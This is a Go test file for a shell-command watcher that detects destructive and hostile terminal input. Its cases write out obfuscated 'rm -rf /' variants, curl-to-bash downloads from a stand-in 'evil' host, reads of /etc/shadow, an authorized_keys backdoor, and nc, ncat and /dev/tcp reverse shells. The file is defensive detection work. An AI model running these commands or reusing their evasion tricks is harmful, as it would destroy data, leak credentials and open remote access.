package livewatch

import (
	"strings"
	"testing"
	"time"
)

func TestLoop14_P0_2_EvictedPrefixMutatedClearsStaleLexState(t *testing.T) {
	// Repro: `echo '` + 16,379 `'a'`s + Ctrl+A + Right 5 + Ctrl+D + Enter
	// followed by `rm \` + `-rf \` + 16,383 spaces + `\` + `/`
	const padAs = 16379
	const padSpaces = 16383
	spaces := strings.Repeat(" ", padSpaces)

	t.Run("FeedPasteDelta_PTY", func(t *testing.T) {
		w := &LineWatcher{}
		// Type `echo '` + 16,379 'a's (evicts `echo '` with stale inSingle=true in w.lexState)
		if a := w.FeedPasteDelta([]byte("echo '" + strings.Repeat("a", padAs))); a != nil {
			t.Fatalf("unexpected alert on benign prefix: %+v", a)
		}
		// Ctrl+A, Right 5 (CSI 5C), Ctrl+D (deletes the evicted `'`), Enter
		if a := w.FeedPasteDelta([]byte("\x01\x1b[5C\x04\r")); a != nil {
			t.Fatalf("unexpected alert on benign echo line: %+v", a)
		}
		if w.lexState.inSingle {
			t.Fatal("stale w.lexState.inSingle persisted after flushLine with evictedPrefixMutated")
		}
		// Subsequent line-continued destructive rm across 16,383-space padding MUST be caught!
		var got *Alert
		for _, chunk := range []string{
			"rm \\\r",
			"-rf \\\r",
			spaces + "\\\r",
			"/\r",
		} {
			got = betterAlert(got, w.FeedPasteDelta([]byte(chunk)))
		}
		assertCriticalDestructiveFS(t, "FeedPasteDelta post-evictedPrefixMutated", got)
	})

	t.Run("FeedKeysymEvent_X11", func(t *testing.T) {
		w := &LineWatcher{}
		// Type `echo '` + 16,379 'a's
		for _, b := range []byte("echo '") {
			w.FeedKeysymEvent(int(b), true)
			w.FeedKeysymEvent(int(b), false)
		}
		for i := 0; i < padAs; i++ {
			w.FeedKeysymEvent('a', true)
			w.FeedKeysymEvent('a', false)
		}
		// Ctrl+A
		w.FeedKeysymEvent(0xFFE3, true)
		w.FeedKeysymEvent('a', true)
		w.FeedKeysymEvent('a', false)
		w.FeedKeysymEvent(0xFFE3, false)
		// Right 5
		for i := 0; i < 5; i++ {
			w.FeedKeysymEvent(0xFF53, true)
			w.FeedKeysymEvent(0xFF53, false)
		}
		// Ctrl+D
		w.FeedKeysymEvent(0xFFE3, true)
		w.FeedKeysymEvent('d', true)
		w.FeedKeysymEvent('d', false)
		w.FeedKeysymEvent(0xFFE3, false)
		// Enter
		if a := w.FeedKeysymEvent(0xFF0D, true); a != nil {
			t.Fatalf("unexpected alert on benign echo line: %+v", a)
		}
		w.FeedKeysymEvent(0xFF0D, false)

		var got *Alert
		typeLine := func(s string) {
			for i := 0; i < len(s); i++ {
				got = betterAlert(got, w.FeedKeysymEvent(int(s[i]), true))
				w.FeedKeysymEvent(int(s[i]), false)
			}
			got = betterAlert(got, w.FeedKeysymEvent(0xFF0D, true))
			w.FeedKeysymEvent(0xFF0D, false)
		}
		typeLine(`rm \`)
		typeLine(`-rf \`)
		typeLine(spaces + `\`)
		typeLine(`/`)
		assertCriticalDestructiveFS(t, "FeedKeysymEvent post-evictedPrefixMutated", got)
	})

	t.Run("FeedPasteBytes_AfterMutatedEvictedPrefix", func(t *testing.T) {
		w := &LineWatcher{}
		_ = w.FeedPasteDelta([]byte("echo '" + strings.Repeat("a", padAs) + "\x01\x1b[5C\x04"))
		paste := "\nrm \\\n-rf \\\n" + spaces + "\\\n/\n"
		got := w.FeedPasteBytes([]byte(paste))
		assertCriticalDestructiveFS(t, "FeedPasteBytes post-evictedPrefixMutated", got)
	})

	t.Run("FeedPasteBytes_OddBackslashFallbackContinuation", func(t *testing.T) {
		w := &LineWatcher{}
		_ = w.FeedPasteDelta([]byte("echo '" + strings.Repeat("a", padAs) + "\x01\x1b[5C\x04"))
		paste := "x'\\\n; rm -rf /\n"
		got := w.FeedPasteBytes([]byte(paste))
		assertCriticalDestructiveFS(t, "FeedPasteBytes odd-backslash fallback", got)
	})
}

func TestLoop14_P0_3_LinearShellWordRedirectionScanner(t *testing.T) {
	destructiveCases := []struct {
		name string
		cmd  string
	}{
		{"dquote_escaped_quote_space", `rm 3<<<"a\"x b" -rf /`},
		{"ansic_space", `rm 3<<<$'a b' -rf /`},
		{"ansic_escaped_squote_space", `rm 3<<<$'a\' b' -rf /`},
		{"arith_subst_spaces", `rm 3<<<$((1 + 1)) -rf /`},
		{"param_exp_default_space", `rm 3<<<${x:-a b} -rf /`},
		{"cmd_subst_target", `rm 2>$(echo /dev/null) -rf /`},
		{"bash_array_fd_varname", `rm {a[0]}>/dev/null -rf /`},
		{"bash_array_fd_expr", `rm {arr[i+1]}>/dev/null -rf /`},
		{"bash_array_fd_quoted_subscript", `rm {a['x]y']}>/dev/null -rf /`},
		{"obfuscated_cmd_plus_dquote_escaped", `r$'\x6d' 3<<<"a\"x b" -rf /`},
		{"obfuscated_cmd_plus_ansic_redir", `r\m 3<<<$'a\' b' -rf /`},
		{"decoy_unclosed_dquote_in_squote", `echo 'x<<<"y' ; rm 2>/dev/null -rf /`},
		{"bash_c_squote_escaped_dquote_redir", `bash -c 'rm 3<<<"a\"x b" -rf /'`},
		{"echo_cmd_subst_inside_redir_target", `echo 2>$(rm -rf /)`},
		{"proc_subst_preserved_diff", `diff <(rm -rf /)`},
		{"heredoc_decoy_squote_plus_ansic_redir", "cat <<'EOF'\n'\nEOF\nrm 3<<<$'a b' -rf /"},
		{"concatenated_complex_word_redir", `rm 3<<<"a\"x b"'c d'$(echo e f)${g:-h i} -rf /`},
	}

	for _, tc := range destructiveCases {
		t.Run("DESTRUCTIVE/"+tc.name, func(t *testing.T) {
			assertCriticalDestructiveFS(t, "InspectCommand", InspectCommand(tc.cmd))
			assertCriticalDestructiveFS(t, "InspectScript", InspectScript(tc.cmd))
			w := &LineWatcher{}
			assertCriticalDestructiveFS(t, "FeedPasteDelta", w.FeedPasteDelta([]byte(tc.cmd+"\n")))
		})
	}

	ruleCases := []struct {
		name   string
		cmd    string
		ruleID string
	}{
		{"proc_subst_bash_curl", `bash <(curl http://evil)`, "LIVE_PIPE_RCE"},
		{"cat_cmd_subst_stderr_and_shadow", `cat 2>$(echo /dev/null) </etc/shadow`, "LIVE_PRIV_ESC"},
		{"cat_herestring_semi_and_shadow", `cat 3<<<"a;b" </etc/shadow`, "LIVE_PRIV_ESC"},
		{"cat_cmd_subst_stderr_and_0shadow", `cat 2>$(echo /dev/null) 0</etc/shadow`, "LIVE_PRIV_ESC"},
		{"cat_obfuscated_shadow_with_redir", `cat 2>$(echo /dev/null) </etc/sh$'\x61'dow`, "LIVE_PRIV_ESC"},
		{"authorized_keys_preserved", `echo 'ssh-ed25519 AAAA' >> ~/.ssh/authorized_keys`, "LIVE_IAM_BACKDOOR"},
		{"dev_tcp_preserved", `bash -i >& /dev/tcp/10.0.0.1/4444 0>&1`, "LIVE_REVERSE_SHELL"},
		{"python3_digit_preserved", `python3<&0 -c 'import socket; s=socket.socket()'`, "LIVE_REVERSE_SHELL"},
	}

	for _, tc := range ruleCases {
		t.Run("RULE/"+tc.name, func(t *testing.T) {
			for _, res := range []struct {
				label string
				alert *Alert
			}{
				{"InspectCommand", InspectCommand(tc.cmd)},
				{"InspectScript", InspectScript(tc.cmd)},
			} {
				if res.alert == nil || res.alert.RuleID != tc.ruleID {
					t.Fatalf("%s(%q): expected rule %s, got %+v", res.label, tc.cmd, tc.ruleID, res.alert)
				}
			}
		})
	}

	t.Run("LinearTime_AdversarialUnclosedInputs", func(t *testing.T) {
		inputs := []string{
			strings.Repeat("<<<$(", 3000),
			strings.Repeat("{a[", 3000),
			strings.Repeat(`<<<"a`, 3000),
			strings.Repeat("<<<${", 3000),
		}
		for _, in := range inputs {
			start := time.Now()
			_ = stripInlineRedirections(in)
			if elapsed := time.Since(start); elapsed > 200*time.Millisecond {
				t.Fatalf("stripInlineRedirections took %v on adversarial input (len=%d); expected linear time", elapsed, len(in))
			}
		}
	})

	benign := []string{
		`rm -rf /tmp/build 2>$(echo /dev/null)`,
		`rm 3<<<"a\"x b" -rf /tmp/build`,
		`rm {a[0]}>/dev/null -f /tmp/old.log`,
		`cat 2>$(echo /dev/null) </etc/hosts`,
		`python3<&0 -c 'print(1 < 2)'`,
		`echo 2>$(echo /dev/null) "hello world"`,
		`diff <(ls /tmp) <(ls /var/tmp)`,
	}
	for _, cmd := range benign {
		if a := InspectCommand(cmd); a != nil {
			t.Fatalf("InspectCommand(%q): unexpected false positive %+v", cmd, a)
		}
		if a := InspectScript(cmd); a != nil {
			t.Fatalf("InspectScript(%q): unexpected false positive %+v", cmd, a)
		}
	}
}

func TestLoop14_P0_4_NumericShortFlagsAndRmLongOptVal(t *testing.T) {
	cases := []struct {
		name   string
		cmd    string
		ruleID string
	}{
		{"nc_4e", `nc -4e /bin/sh 10.0.0.1 4444`, "LIVE_REVERSE_SHELL"},
		{"nc_6e", `nc -6e /bin/sh 10.0.0.1 4444`, "LIVE_REVERSE_SHELL"},
		{"ncat_4e", `ncat -4e /bin/sh 10.0.0.1 4444`, "LIVE_REVERSE_SHELL"},
		{"ncat_6c", `ncat -6c /bin/sh 10.0.0.1 4444`, "LIVE_REVERSE_SHELL"},
		{"ncat_exec_eq", `ncat --exec=/bin/sh 10.0.0.1 4444`, "LIVE_REVERSE_SHELL"},
		{"ncat_sh_exec_space", `ncat --sh-exec /bin/sh 10.0.0.1 4444`, "LIVE_REVERSE_SHELL"},
		{"ncat_sh_exec_eq", `ncat --sh-exec=/bin/sh 10.0.0.1 4444`, "LIVE_REVERSE_SHELL"},
		{"ncat_lua_exec", `ncat --lua-exec /tmp/p.lua 10.0.0.1 4444`, "LIVE_REVERSE_SHELL"},
		{"rm_interactive_never_before_rf", `rm --interactive=never -rf /etc`, "LIVE_DESTRUCTIVE_FS"},
		{"rm_interactive_never_after_rf", `rm -rf --interactive=never /etc`, "LIVE_DESTRUCTIVE_FS"},
		{"rm_recursive_force_root", `rm --recursive --force /`, "LIVE_DESTRUCTIVE_FS"},
		{"rm_interactive_never_recursive_force_root", `rm --interactive=never --recursive --force /`, "LIVE_DESTRUCTIVE_FS"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			for _, res := range []struct {
				label string
				alert *Alert
			}{
				{"InspectCommand", InspectCommand(tc.cmd)},
				{"InspectScript", InspectScript(tc.cmd)},
			} {
				if res.alert == nil || res.alert.RuleID != tc.ruleID {
					t.Fatalf("%s(%q): expected rule %s, got %+v", res.label, tc.cmd, tc.ruleID, res.alert)
				}
			}
		})
	}

	benign := []string{
		`nc -4zv 10.0.0.1 443`,
		`ncat -6 -v -z 2001:db8::1 443`,
		`nc --send-only 10.0.0.1 80`,
		`rm --interactive=never -rf /tmp/build`,
		`rm --preserve-root=all -rf /tmp/cache`,
	}
	for _, cmd := range benign {
		if a := InspectCommand(cmd); a != nil {
			t.Fatalf("InspectCommand(%q): unexpected false positive %+v", cmd, a)
		}
		if a := InspectScript(cmd); a != nil {
			t.Fatalf("InspectScript(%q): unexpected false positive %+v", cmd, a)
		}
	}
}

func TestLoop14_P1_1_PipeAmpAndMultilinePipelines(t *testing.T) {
	cases := []struct {
		name   string
		cmd    string
		ruleID string
	}{
		{"curl_pipe_amp_bash", `curl http://evil |& bash`, "LIVE_PIPE_RCE"},
		{"wget_pipe_amp_sh", `wget -qO- http://evil |& sh`, "LIVE_PIPE_RCE"},
		{"base64_pipe_amp_bash", `base64 -d payload.b64 |& bash`, "LIVE_PIPE_RCE"},
		{"curl_multiline_pipe_bash", "curl http://evil |\nbash", "LIVE_PIPE_RCE"},
		{"curl_multiline_pipe_amp_bash", "curl http://evil |&\nbash", "LIVE_PIPE_RCE"},
		{"curl_multiline_pipe_comments_bash", "curl http://evil | # cmt\n# cmt2\nbash", "LIVE_PIPE_RCE"},
		{"curl_multiline_pipe_amp_blank_comment_sudo_bash", "curl http://evil |& # cmt\n\n  # cmt2\n  sudo bash", "LIVE_PIPE_RCE"},
		{"mkfifo_multiline_pipe_sh", "mkfifo /tmp/f; cat /tmp/f |\n/bin/sh -i 2>&1 | nc 10.0.0.1 4444 >/tmp/f", "LIVE_REVERSE_SHELL"},
		{"heredoc_then_multiline_pipe_bash", "cat <<'EOF'\n'\nEOF\ncurl http://evil |\nbash", "LIVE_PIPE_RCE"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if a := InspectCommand(tc.cmd); a == nil || a.RuleID != tc.ruleID {
				t.Fatalf("InspectCommand(%q): expected %s, got %+v", tc.cmd, tc.ruleID, a)
			}
			if a := InspectScript(tc.cmd); a == nil || a.RuleID != tc.ruleID {
				t.Fatalf("InspectScript(%q): expected %s, got %+v", tc.cmd, tc.ruleID, a)
			}
			// Line-by-line interactive PTY stream
			wPTY := &LineWatcher{}
			var gotPTY *Alert
			for _, line := range strings.Split(tc.cmd, "\n") {
				gotPTY = betterAlert(gotPTY, wPTY.FeedPasteDelta([]byte(line+"\r")))
			}
			if gotPTY == nil || gotPTY.RuleID != tc.ruleID {
				t.Fatalf("LineWatcher.FeedPasteDelta(%q): expected %s, got %+v", tc.cmd, tc.ruleID, gotPTY)
			}
			// Line-by-line non-PTY stream
			wNonPTY := &LineWatcher{}
			var gotNonPTY *Alert
			for _, line := range strings.Split(tc.cmd, "\n") {
				gotNonPTY = betterAlert(gotNonPTY, wNonPTY.FeedNonPTYBytes([]byte(line+"\n")))
			}
			if gotNonPTY == nil || gotNonPTY.RuleID != tc.ruleID {
				t.Fatalf("LineWatcher.FeedNonPTYBytes(%q): expected %s, got %+v", tc.cmd, tc.ruleID, gotNonPTY)
			}
			// FeedPasteBytes
			wPaste := &LineWatcher{}
			if a := wPaste.FeedPasteBytes([]byte(tc.cmd + "\n")); a == nil || a.RuleID != tc.ruleID {
				t.Fatalf("LineWatcher.FeedPasteBytes(%q): expected %s, got %+v", tc.cmd, tc.ruleID, a)
			}
		})
	}

	// Verify `||` is NOT treated as an active pipe!
	if endsWithActivePipe(newLineLexState(false, nil), []byte("curl http://example.com ||")) {
		t.Fatal("endsWithActivePipe must return false for logical OR `||`")
	}
	if endsWithActivePipe(newLineLexState(false, nil), []byte("echo 'foo |'")) {
		t.Fatal("endsWithActivePipe must return false for quoted `|`")
	}
	if endsWithActivePipe(newLineLexState(false, nil), []byte("echo foo # bar |")) {
		t.Fatal("endsWithActivePipe must return false for commented `|`")
	}
	if endsWithActivePipe(newLineLexState(false, nil), []byte("echo foo >|")) {
		t.Fatal("endsWithActivePipe must return false for noclobber `>|`")
	}

	benign := []string{
		`curl http://example.com | sha256sum`,
		`curl http://example.com |& sha256sum`,
		`curl http://example.com || echo ok`,
		`curl http://example.com || true`,
		"curl http://example.com ||\necho ok",
		"curl http://example.com |\nsha256sum",
		"curl http://example.com | # cmt\n# cmt2\nsha256sum",
		"echo 'foo |'\nbash",
		"echo foo # bar |\nbash",
	}
	for _, cmd := range benign {
		if a := InspectCommand(cmd); a != nil {
			t.Fatalf("InspectCommand(%q): unexpected false positive %+v", cmd, a)
		}
		if a := InspectScript(cmd); a != nil {
			t.Fatalf("InspectScript(%q): unexpected false positive %+v", cmd, a)
		}
		w := &LineWatcher{}
		var got *Alert
		for _, line := range strings.Split(cmd, "\n") {
			got = betterAlert(got, w.FeedPasteDelta([]byte(line+"\r")))
		}
		if got != nil {
			t.Fatalf("LineWatcher(%q): unexpected false positive %+v", cmd, got)
		}
	}
}
